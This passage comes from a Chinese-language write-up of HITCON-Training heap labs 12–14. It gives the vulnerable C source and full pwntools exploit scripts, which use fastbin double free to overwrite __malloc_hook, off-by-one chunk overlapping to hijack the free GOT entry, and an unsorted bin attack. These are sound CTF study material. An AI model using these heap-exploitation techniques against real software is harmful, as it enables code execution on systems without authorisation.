	signal(SIGALRM,handler);
	alarm(TIMEOUT);
}

int main(){
	init();
	int choice ;
	char buf[10];
	while(1){
		menu();
		read(0,buf,8);
		choice = atoi(buf);
		switch(choice){
			case 1:
				add();
				break ;
			case 2:
				visit();
				break ;
			case 3:
				del();
				break ;
			case 4:
				clean();
				break ;
			case 5:
				puts("See you next time.");
				exit(0);
			default :
				puts("Invalid choice");
				break ;
		}

	}

}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab12/secretgarden'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

跟上一题类似, 但是这次没有了 change 的机会, 不过可以多次 free, 存在 Double Free

HITCON Training 这个 GitHub 仓库本身就比较老, 结合网上的 writeup 估计考的是 Fastbin Attack, 于是我就换了个老版本的 gblic 2.23, 这样省去了前面填 tcache 的过程

这道题本来的思路应该是构造 Double Free 修改 fd 指针指向某个函数的 GOT 然后修改为 magic 函数, 但因为 fastbin 对 chunk size 有限制, 我在 GOT 表内一直没有找到合适的偏移, 于是就换了种方法, 用 Unsorted Bin Leak + Fastbin Double Free 直接 RCE

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./secretgarden_patch')
libc = ELF('./libc-2.23_debug.so')

def add(length, name, color):
    p.sendlineafter(b': ', b'1')
    p.sendlineafter(b':', str(length).encode())
    p.sendlineafter(b':', name)
    p.sendlineafter(b':', color)

def visit():
    p.sendlineafter(b': ', b'2')

def delete(idx):
    p.sendlineafter(b': ', b'3')
    p.sendlineafter(b':', str(idx).encode())

def clean():
    p.sendlineafter(b': ', b'4')

# 申请一个 0x30 fastbin chunk
# 防止后续 malloc(struct) 时切割 unsorted bin 内的 0x100 chunk
add(0x100, b'aa', b'aa') # 0
add(0x20, b'aa', b'aa') # 1

delete(0)
delete(1)

add(0x100, b'', b'a') # 2
visit()

p.recvuntil('[2] :')

# ASLR 最低 3 字节不会变化, add 时, 偏移的最低 1 字节会被覆盖为 \x0a, 这里将它恢复回来
addr = p.recv(6).ljust(0x8, b'\x00')
libc.address = u64(b'\x78' + addr[1:]) - 0x3c4b78
malloc_hook = libc.symbols['__malloc_hook']
one_gadget = libc.address + 0xf1247

log.info(f'__malloc_hook {hex(malloc_hook)}')

# x/x &__malloc_hook - 3 -> 0x0000007f
add(0x60, b'aa', b'aa') # 3
add(0x60, b'aa', b'aa') # 4

# 3 -> 4 -> 3
delete(3)
delete(4)
delete(3)

add(0x60, p64(malloc_hook - 27 - 8), b'aa') # idx = 3
add(0x60, b'aa', b'aa') # idx = 4
add(0x60, b'aa', b'aa') # idx = 3
add(0x60, b'a' * 19 + p64(one_gadget), b'aa')
# add(0x60, cyclic(30), b'aa')

p.sendlineafter(b': ', b'1')
p.interactive()
```

首先构造一个 unsorted bin chunk, 注意不要和 top chunk 挨着, 否则会被合并, 这里我在下面申请了个 fastbin chunk

然后通过 unsorted bin 释放后的 fd/bk 指针泄露 libc (参考 0xGame 2024 Week 4 UAF)

add 的时候必须得写入至少一个字节 (length > 0), 但这样会覆盖 fd 指针的最低 1 字节, 不过好在 ASLR 下 libc 的最低 3 字节不会变化, 所以 gdb 调试一下然后手动修改偏移就行

后续需要利用地址错位来构造符合 fastbin size 要求的 fake chunk, 我用的是 `__malloc_hook` 再往前 27 + 8 = 35 字节的地址

![image-20241111165027505](./images/06.webp)

后面往 `__malloc_hook` 写入 one gadget 的时候还需要在前面添加 padding, 这个 padding 用 cyclic 找会快很多

先随便输一大段 `cyclic(30)`, 配合 gdb 查看 `__malloc_hook` 当前的值, 然后执行 `cyclic -c amd64 -l xxx` 就可以计算出还需要多少 padding

## Lab 13 - heapcreator

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void read_input(char *buf,size_t size){
	int ret ;
    ret = read(0,buf,size);
    if(ret <=0){
        puts("Error");
        _exit(-1);
    }
}

struct heap {
	size_t size ;
	char *content ;
};

struct heap *heaparray[10];

void menu(){
	puts("--------------------------------");
	puts("          Heap Creator          ");
	puts("--------------------------------");
	puts(" 1. Create a Heap               ");
	puts(" 2. Edit a Heap                 ");
	puts(" 3. Show a Heap                 ");
	puts(" 4. Delete a Heap               ");
	puts(" 5. Exit                        ");
	puts("--------------------------------");
	printf("Your choice :");
}

void create_heap(){
	int i ;
	char buf[8];
	size_t size = 0;
	for(i = 0 ; i < 10 ; i++){
		if(!heaparray[i]){
			heaparray[i] = (struct heap *)malloc(sizeof(struct heap));
			if(!heaparray[i]){
				puts("Allocate Error");
				exit(1);
			}
			printf("Size of Heap : ");
			read(0,buf,8);
			size = atoi(buf);
			heaparray[i]->content = (char *)malloc(size);
			if(!heaparray[i]->content){
				puts("Allocate Error");
				exit(2);
			}
			heaparray[i]->size = size ;
			printf("Content of heap:");
			read_input(heaparray[i]->content,size);
			puts("SuccessFul");
			break ;
		}
	}
}

void edit_heap(){
	int idx ;
	char buf[4];
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= 10){
		puts("Out of bound!");
		_exit(0);
	}
	if(heaparray[idx]){
		printf("Content of heap : ");
		read_input(heaparray[idx]->content,heaparray[idx]->size+1);
		puts("Done !");
	}else{
		puts("No such heap !");
	}
}

void show_heap(){
	int idx ;
	char buf[4];
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= 10){
		puts("Out of bound!");
		_exit(0);
	}
	if(heaparray[idx]){
		printf("Size : %ld\nContent : %s\n",heaparray[idx]->size,heaparray[idx]->content);
		puts("Done !");
	}else{
		puts("No such heap !");
	}

}

void delete_heap(){
	int idx ;
	char buf[4];
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= 10){
		puts("Out of bound!");
		_exit(0);
	}
	if(heaparray[idx]){
		free(heaparray[idx]->content);
		free(heaparray[idx]);
		heaparray[idx] = NULL ;
		puts("Done !");
	}else{
		puts("No such heap !");
	}

}

int main(){
	char buf[4];
	setvbuf(stdout,0,2,0);
	setvbuf(stdin,0,2,0);
	while(1){
		menu();
		read(0,buf,4);
		switch(atoi(buf)){
			case 1 :
				create_heap();
				break ;
			case 2 :
				edit_heap();
				break ;
			case 3 :
				show_heap();
				break ;
			case 4 :
				delete_heap();
				break ;
			case 5 :
				exit(0);
				break ;
			default :
				puts("Invalid Choice");
				break;
		}

	}
	return 0 ;
}
```

patched with glibc 2.23

思路是 Off By One + Chunk Overlapping

edit heap 的时候 size 多加了个 1, 导致可以覆盖下个 chunk (struct heap) 的 size 位, 存在 Off By One

对于这道题目, 控制下一个 chunk 的大小, 可以使得 heap chunk 和 content chunk 的部分重叠

在 free 的时候, 会先 free content chunk, 然后再 free heap chunk, 后续申请时会先申请 heap chunk, 然后再申请 content chunk

因为这个时候 content chunk 和 heap chunk 的部分是重叠的, 所以可以通过 content chunk 间接修改 heap chunk 的内容, 在这里则是 heap struct 里面的 content 指针

修改指针之后便可以通过 show heap 泄露任意地址, 或者是通过 edit heap 写入任意地址

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./heapcreator_patch')
e = ELF('./heapcreator_patch')
libc = ELF('./libc-2.23_debug.so')

def create(size, content):
    p.sendlineafter(b':', b'1')
    p.sendlineafter(b': ', str(size).encode())
    p.sendlineafter(b':', content)

def edit(idx, content):
    p.sendlineafter(b':', b'2')
    p.sendlineafter(b':', str(idx).encode())
    p.sendafter(b': ', content)

def show(idx):
    p.sendlineafter(b':', b'3')
    p.sendlineafter(b':', str(idx).encode())

def delete(idx):
    p.sendlineafter(b':', b'4')
    p.sendlineafter(b':', str(idx).encode())

free_got = e.got['free']

create(0x18, b'aa') # 0
create(0x10, b'aa') # 1

edit(0, b'/bin/sh\x00' + b'a' * 0x10 + p8(0x41))
delete(1)

payload = p64(0x0) * 3 + p64(0x21) + p64(0x40) + p64(free_got)
create(0x30, payload) # 1

show(1)
p.recvuntil('Content : ')

free_addr = u64(p.recv(6).ljust(0x8, b'\x00'))
libc.address = free_addr - libc.symbols['free']
system_addr = libc.symbols['system']

edit(1, p64(system_addr))
delete(0)

p.interactive()
```

注意第一次 malloc 的大小是 0x18, 在对齐之后 chunk 大小会变成 0x20, 同时 user data 部分会复用下一个 chunk 的 prev_size 位, 正是因为这个复用所以才能通过 Off By One 修改下一个 chunk 的 size 位

同时第二次 malloc 的大小是 0x10, 实际 chunk 大小为 0x20, 这个是为后续的 Chunk Overlapping 做准备, 如果不是 0x20, 那么后面再次 create chunk 的时候就无法实现 content chunk 和 heap chunk 的重叠, 因为此时会从 top chunk 中切割出 0x20 作为 heap chunk (通过 Off By One 覆盖到 top chunk 往后的位置也许可以? 但我还没试过)

## Lab 14 - magicheap

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void read_input(char *buf,size_t size){
	int ret ;
    ret = read(0,buf,size);
    if(ret <=0){
        puts("Error");
        _exit(-1);
    }
}

char *heaparray[10];
unsigned long int magic = 0 ;

void menu(){
	puts("--------------------------------");
	puts("       Magic Heap Creator       ");
	puts("--------------------------------");
	puts(" 1. Create a Heap               ");
	puts(" 2. Edit a Heap                 ");
	puts(" 3. Delete a Heap               ");
	puts(" 4. Exit                        ");
	puts("--------------------------------");
	printf("Your choice :");
}

void create_heap(){
	int i ;
	char buf[8];
	size_t size = 0;
	for(i = 0 ; i < 10 ; i++){
		if(!heaparray[i]){
			printf("Size of Heap : ");
			read(0,buf,8);
			size = atoi(buf);
			heaparray[i] = (char *)malloc(size);
			if(!heaparray[i]){
				puts("Allocate Error");
				exit(2);
			}
			printf("Content of heap:");
			read_input(heaparray[i],size);
			puts("SuccessFul");
			break ;
		}
	}
}

void edit_heap(){
	int idx ;
	char buf[4];
	size_t size ;
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= 10){
		puts("Out of bound!");
		_exit(0);
	}
	if(heaparray[idx]){
		printf("Size of Heap : ");
		read(0,buf,8);
		size = atoi(buf);
		printf("Content of heap : ");
		read_input(heaparray[idx] ,size);
		puts("Done !");
	}else{
		puts("No such heap !");
	}
}

void delete_heap(){
	int idx ;
	char buf[4];
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= 10){
		puts("Out of bound!");
		_exit(0);
	}
	if(heaparray[idx]){
		free(heaparray[idx]);
		heaparray[idx] = NULL ;
		puts("Done !");
	}else{
		puts("No such heap !");
	}

}

void l33t(){
	system("cat /home/magicheap/flag");
}

int main(){
	char buf[8];
	setvbuf(stdout,0,2,0);
	setvbuf(stdin,0,2,0);
	while(1){
		menu();
		read(0,buf,8);
		switch(atoi(buf)){
			case 1 :
				create_heap();
				break ;
			case 2 :
				edit_heap();
				break ;
			case 3 :
				delete_heap();
				break ;
			case 4 :
				exit(0);
				break ;
			case 4869 :
				if(magic > 4869){
					puts("Congrt !");
					l33t();
				}else
					puts("So sad !");
				break ;
			default :
				puts("Invalid Choice");
				break;
		}

	}
	return 0 ;
}
```

需要 magic > 4869 才能拿到 flag

edit heap 存在堆溢出, 可以结合 Unsorted Bin Attack, 将任意地址改成一个较大的数

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./magicheap_patch')
e = ELF('./magicheap_patch')

def create(size, content):
    p.sendlineafter(b':', b'1')
    p.sendlineafter(b': ', str(size).encode())
    p.sendlineafter(b':', content)

def edit(idx, size, content):
    p.sendlineafter(b':', b'2')
    p.sendlineafter(b':', str(idx).encode())
    p.sendlineafter(b': ', str(size).encode())
    p.sendafter(b': ', content)

def delete(idx):
    p.sendlineafter(b':', b'3')
    p.sendlineafter(b':', str(idx).encode())

magic = e.symbols['magic']

create(0x10, b'aa') # 0
create(0x90, b'aa') # 1
create(0x10, b'aa') # 2

delete(1)

prev_size = p64(0x0)
chunk_size = p64(0xa0)
fd = p64(0x10)
bk = p64(magic - 0x10)
payload = b'a' * 0x10 + prev_size + chunk_size + fd + bk

edit(0, len(payload), payload)
create(0x90, b'aa')

p.sendlineafter(b':', b'4869')
p.interactive()
```

<https://elixir.bootlin.com/glibc/glibc-2.23/source/malloc/malloc.c#L3516>

<https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/unsorted-bin-attack/#unsorted-bin-attack_1>

这个就不细说了, CTF Wiki 和源码已经写的很清楚了

## Lab 15 - zoo

C++ Pwn

先咕一会
